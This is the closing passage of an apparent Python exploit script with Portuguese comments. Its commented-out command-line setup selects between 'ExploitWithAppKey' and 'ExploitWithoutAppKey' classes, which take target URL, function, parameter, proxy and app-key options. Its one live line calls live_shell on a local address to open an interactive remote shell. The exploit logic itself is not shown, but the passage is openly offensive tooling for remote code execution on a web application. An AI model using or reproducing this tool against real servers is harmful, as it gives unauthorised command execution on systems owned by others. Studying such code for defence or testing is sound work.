    #parser.add_argument("-i", "--shell", help="Abrir shell interativo (usa live_shell(url))", action="store_true")

    #args = parser.parse_args()
    #if args.shell:
      #  live_shell(args.url)
     #   return
    #if args.app_key is not None:
     #   exploit = ExploitWithAppKey(args.url, args.debug, args.function, args.param,
                                    #args.headers, args.proxy, args.app_key)
    #else:
   #     exploit = ExploitWithoutAppKey(args.url, args.debug, args.function, args.param,
                                     #  args.headers, args.proxy, args.check, args.force)
  #  exploit.run()


#if __name__ == "__main__":
 #   main()




live_shell('http://127.0.0.1:8080/')
